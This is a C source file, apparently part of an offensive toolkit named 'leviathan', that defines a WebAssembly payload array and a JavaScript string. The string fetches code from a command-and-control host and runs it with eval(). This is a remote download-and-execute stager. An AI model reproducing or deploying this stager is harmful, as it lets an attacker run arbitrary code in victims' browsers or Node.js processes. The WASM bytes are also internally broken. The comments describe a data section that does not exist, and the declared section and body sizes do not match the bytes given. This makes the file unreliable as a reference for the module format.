/*
 * WASM (WebAssembly) payload — executes JavaScript eval via WASM
 *
 * This is not native shellcode but a WASM module that, when loaded
 * in a browser or Node.js environment, calls JavaScript eval() with
 * a payload string. The WASM module exports a function `run()`.
 *
 * Binary format: WASM magic + version + type section + function section
 * + export section + code section.
 *
 * The JS payload string is embedded in the data section.
 */
#include "../include/leviathan.h"

const u8 payload_wasm[] = {
    /* WASM magic: \0asm */
    0x00, 0x61, 0x73, 0x6D,
    /* WASM version: 1 */
    0x01, 0x00, 0x00, 0x00,

    /* Type section (id=1) */
    0x01, 0x04, 0x01, 0x00, 0x00, 0x00,  /* one function: () -> () */

    /* Function section (id=3) */
    0x03, 0x02, 0x01, 0x00,  /* one function, type 0 */

    /* Export section (id=7) */
    0x07, 0x07, 0x01,       /* one export */
    0x03, 0x72, 0x75, 0x6E, /* name: "run" */
    0x00, 0x00,             /* kind: function, index: 0 */

    /* Code section (id=10) */
    0x0A, 0x06,             /* section size: 6 */
    0x01,                   /* one function body */
    0x04,                   /* body size: 4 */
    0x00,                   /* local count: 0 */
    0x0B,                   /* end instruction */
    0x0B                    /* end of code section */
};

/* The JavaScript payload that the WASM host should eval */
const char *wasm_js_payload =
    "fetch('https://c2.leviathan.nym/p').then(r=>r.text()).then(eval)";
